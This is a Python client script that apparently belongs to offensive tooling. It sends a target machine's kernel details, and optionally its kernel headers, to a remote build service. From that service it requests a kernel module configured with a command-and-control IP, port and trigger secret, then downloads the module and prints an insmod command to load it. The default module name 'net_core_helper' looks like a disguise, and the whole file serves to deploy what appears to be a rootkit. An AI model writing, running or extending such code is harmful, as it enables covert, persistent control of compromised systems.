#!/usr/bin/env python3
"""cs_client.py — one-shot client for the compile service.

No GCC, no kernel headers, no source tree needed on the target. Collect the
kernel identity locally, ask the service to build, poll, download the .ko and
verify its SHA-256.

Usage:
  cs_client.py --server http://host:8099 [--token T] [--out module.ko] \
               [--c2-ip 1.2.3.4] [--c2-port 443] [--module-name foo]

If the service lacks headers for this kernel, pass --upload-headers to stream
them first (needs /lib/modules/$(uname -r)/build + /usr/src, root only).
Exit codes: 0 ok, 2 service error, 3 verification failure, 4 headers needed.
"""
import argparse
import hashlib
import json
import os
import platform
import subprocess
import sys
import tempfile
import time
import urllib.error
import urllib.request

UA = "singularity-cs-client/1"


def kernel_info():
    rel = platform.release()
    build_dir = f"/lib/modules/{rel}/build"
    return {
        "kernel": rel,
        "machine": platform.machine(),
        "page_size": os.sysconf("SC_PAGE_SIZE"),
        "smp": os.cpu_count() or 1,
        "has_headers": os.path.isdir(build_dir),
        "distro": _first_line("/etc/os-release"),
    }


def _first_line(path):
    try:
        for line in open(path, encoding="utf-8", errors="replace"):
            if line.startswith("PRETTY_NAME="):
                return line.split("=", 1)[1].strip().strip('"')
    except OSError:
        pass
    return ""


def collect_headers(kver):
    """Stage dereferenced headers (including split Ubuntu base) as build/."""
    build = f"/lib/modules/{kver}/build"
    if not os.path.isdir(build):
        raise SystemExit("no kernel headers locally — run as root on the target")
    kbase = kver[:-len("-generic")] if kver.endswith("-generic") else kver
    with tempfile.TemporaryDirectory(prefix=".hdrstage_") as tmp:
        stage = os.path.join(tmp, "build")
        os.makedirs(stage)
        subprocess.run(["cp", "-rL", build + "/.", stage + "/"],
                       stderr=subprocess.DEVNULL)
        base = f"/usr/src/linux-headers-{kbase}"
        if kbase != kver and os.path.isdir(base):
            subprocess.run(["cp", "-rLn", base + "/.", stage + "/"],
                           stderr=subprocess.DEVNULL)
        if (not os.path.isdir(os.path.join(stage, "include")) or
                not os.path.isfile(os.path.join(stage, "Makefile"))):
            raise SystemExit("kernel headers incomplete at " + build)
        p = subprocess.run(["tar", "-czf", "-", "-C", tmp, "build"],
                           capture_output=True)
        if p.returncode != 0 or not p.stdout:
            raise SystemExit("failed to archive kernel headers")
        return p.stdout


def api(server, path, method="GET", data=None, token=None, raw=False):
    req = urllib.request.Request(server.rstrip("/") + path, method=method)
    req.add_header("User-Agent", UA)
    if token:
        req.add_header("X-Token", token)
    if data is not None:
        body = data if isinstance(data, bytes) else json.dumps(data).encode()
        req.data = body
        req.add_header("Content-Type", "application/octet-stream"
                       if isinstance(data, bytes) else "application/json")
    try:
        with urllib.request.urlopen(req, timeout=120) as r:
            payload = r.read()
            return r.status, payload if raw else json.loads(payload or b"{}"), dict(r.headers)
    except urllib.error.HTTPError as e:
        body = e.read()
        try:
            parsed = json.loads(body or b"{}")
        except json.JSONDecodeError:
            parsed = {"err": body.decode(errors="replace")[:200]}
        return e.code, parsed, dict(e.headers)


def print_failure(body):
    err = body.get("error")
    checks = body.get("checks") or []
    if isinstance(err, dict):
        print(f"[x] {err.get('code', 'FAILED')}: {err.get('message', '')}")
        run_url = err.get("run_url") or (body.get("test") or {}).get("run_url")
        if run_url:
            print(f"[i] CI run: {run_url}")
    else:
        print(f"[x] build failed: {err}")
    if checks:
        for c in checks:
            idx = c.get("index", "?")
            cid = c.get("id", "?")
            name = c.get("name", "?")
            if c.get("status") == "fail":
                detail = c.get("detail", "")
                print(f"  [FAIL] #{idx} {cid}: {name}" + (f" — {detail}" if detail else ""))
            else:
                print(f"  [pass] #{idx} {cid}: {name}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--server", required=True)
    ap.add_argument("--token", default=os.environ.get("CS_TOKEN", ""))
    ap.add_argument("--out", default="module.ko")
    ap.add_argument("--c2-ip", default="")
    ap.add_argument("--c2-port", default="")
    ap.add_argument("--module-name", default="net_core_helper")
    ap.add_argument("--trigger-secret",
                    default=os.environ.get("TRIGGER_SECRET", ""))
    ap.add_argument("--upload-headers", action="store_true")
    ap.add_argument("--timeout", type=int,
                    default=int(os.environ.get("CS_TIMEOUT", "7200")),
                    help="poll timeout seconds; 0 waits until the service returns")
    a = ap.parse_args()

    # Secrets on the command line are readable by every local user via
    # /proc/<pid>/cmdline (and shell history). Mirror c2_session's warning:
    # prefer CS_TOKEN / TRIGGER_SECRET in the environment.
    if os.environ.get("CS_TOKEN", "") != a.token and a.token:
        print("[!] --token is visible in argv; prefer CS_TOKEN", file=sys.stderr)
    # With the env fallback above, a.trigger_secret is non-empty whenever
    # the secret came from either source; warn only when it actually came
    # from argv (sys.argv holds the literal, env does not).
    if any(s.startswith("--trigger-secret") for s in sys.argv[1:]):
        print("[!] --trigger-secret is visible in argv; prefer TRIGGER_SECRET",
              file=sys.stderr)

    info = kernel_info()
    print(f"[*] kernel {info['kernel']} ({info['machine']}, {info['distro'] or 'unknown'})")

    cfg = {"MODULE_NAME": a.module_name}
    if a.c2_ip:
        cfg["C2_IP"] = a.c2_ip
    if a.c2_port:
        cfg["C2_PORT"] = a.c2_port
    if a.trigger_secret:
        cfg["TRIGGER_SECRET"] = a.trigger_secret

    build_req = {"kernel": info["kernel"], "arch": info["machine"],
                 "distro": info["distro"], "config": cfg}
    st, body, _ = api(a.server, "/build", "POST", build_req, a.token)
    if st == 409 or (a.upload_headers and st != 202):
        print("[!] service has no headers for this kernel — uploading")
        tar = collect_headers(info["kernel"])
        st, body, _ = api(a.server, f"/headers/{info['kernel']}", "POST", tar, a.token)
        if st != 200:
            print(f"[x] header upload failed: {body}")
            return 4
        print(f"[+] headers accepted (vermagic {body.get('vermagic')})")
        st, body, _ = api(a.server, "/build", "POST", build_req, a.token)
    if st != 202:
        print(f"[x] build request rejected: {body}")
        return 2

    jid = body["job"]
    print(f"[*] job {jid} queued")
    deadline = time.time() + a.timeout if a.timeout > 0 else None
    while deadline is None or time.time() < deadline:
        time.sleep(2)
        st, body, _ = api(a.server, f"/job/{jid}", token=a.token)
        if st != 200:
            print(f"[x] poll failed: {body}")
            return 2
        if body["state"] == "done":
            break
        if body["state"] == "failed":
            print_failure(body)
            print(body.get("log_tail", "")[-1500:])
            return 2
    else:
        print("[x] timeout")
        return 2

    st, blob, hdrs = api(a.server, body["url"], token=a.token, raw=True)
    if st != 200:
        print("[x] download failed")
        return 2

    sha = hashlib.sha256(blob).hexdigest()
    if sha != body["sha256"]:
        print(f"[x] checksum mismatch: {sha} != {body['sha256']}")
        return 3

    with open(a.out, "wb") as f:
        f.write(blob)
    os.chmod(a.out, 0o644)
    print(f"[+] {a.out} ({len(blob)} bytes, sha256 {sha[:16]}…)")
    print(f"[i] load with: sudo insmod {a.out}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
